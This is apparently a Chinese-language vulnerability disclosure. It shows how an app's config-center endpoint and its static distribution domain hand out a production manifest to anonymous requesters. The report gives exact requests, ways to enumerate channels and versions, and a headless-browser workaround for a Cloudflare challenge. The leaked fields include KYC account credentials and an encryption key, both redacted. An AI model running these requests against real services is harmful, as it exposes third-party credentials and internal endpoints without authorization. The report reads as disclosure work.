# App 配置中心匿名下发生产配置 manifest（getFilePath → manifest.json）

## 前置
- 目标 App 有独立配置中心域（本例 appcfg.<vendor-domain>）与静态分发域（本例 appcfg.btloginc.com，可与配置中心不同域）
- 零账号、零 Token、零 Cookie
- 参数契约来自 APK 反编译（classes7.dex 中 `Lkp/a;->c(Z)V` 一类配置请求构造），也可用字段 oracle 逐个试出
- 执行机若挂系统代理/MITM，curl 加 `--noproxy '*'`（本例平台记录代理对该域 502/TLS EOF）

## 1) 取配置文件地址
```
POST /api/cfg_center/public/getFilePath HTTP/1.1
Host: appcfg.<vendor-domain>
Content-Type: application/json

{"companyId":"1","type":"vest","versionApp":"8998","clientType":"android","vestName":"btcc1_android","methodChannel":"","telphone":""}
```
→ 200
```
{"code":0,"msg":"成功","data":{"filePath":"https://appcfg.btloginc.com/1/vest/app/btcc1_android/8998/main/open_account/20261116114253/manifest.json","version":"20261116114253"}}
```
必填：type / versionApp / clientType / vestName；缺任一 → `{"code":9998,"msg":"参数不能为空"}`
渠道名或版本号不存在 → `data.filePath = null`（可据此枚举渠道与版本）

## 2) 下载 manifest
```
GET https://appcfg.btloginc.com/1/vest/app/btcc1_android/8998/main/open_account/<version>/manifest.json
```
- 该域前置 **Cloudflare Managed Challenge**：curl 只会拿到挑战页，需用能执行 JS 的浏览器（Playwright headless Chromium 可通过），仍然无需账号/cookie
- 200，约 51 KB JSON，关键字段：
  - `TruliooInfo.username` / `TruliooInfo.password` —— 第三方 KYC 生产账号口令（password 已脱敏为 &lt;REDACTED&gt;）
  - `encryptKey` —— 业务加解密 key（已脱敏）
  - `BaseCppHttpKdUrlKey` —— 内部服务地址（形如 `https://bidprice.<internal>:8092/`）
  - `Env: "real"`

## 判据
1. 第一步 200 且 `code=0`、filePath 指向分发域并带 version → 匿名可调到配置中心 handler
2. 第二步 200 且 JSON 内含上述敏感字段 → 生产配置匿名可读

## 失败常见原因
- `9998 参数不能为空`：字段契约不对，回 APK 重新核字段名（可能按渠道/客户端类型不同）
- `filePath=null`：vestName/versionApp 组合不存在，换已知渠道名与版本号
- 分发域返回 CF 挑战/403：不是权限问题，换真浏览器；不要判成"需要登录"
- 502 / TLS EOF：本机代理或平台 MITM 导致，改直连
- 静态域其余路径一律 nginx 404（含 `..%2f` 穿越、目录列举、robots.txt）—— 不要在这条线上找任意文件读取

## 影响与边界
- 同一份 manifest 也会随 APK assets 分发，故其中口令未必是"首次泄露"；本条新增价值在于：**服务端配置下发接口 + 静态分发域都无鉴权**，任意人可随时重新拉取最新生产配置（口令轮换后仍会同步泄露）
- 拿到口令后仅做归属与有效性说明，不用于未授权登录第三方 KYC 服务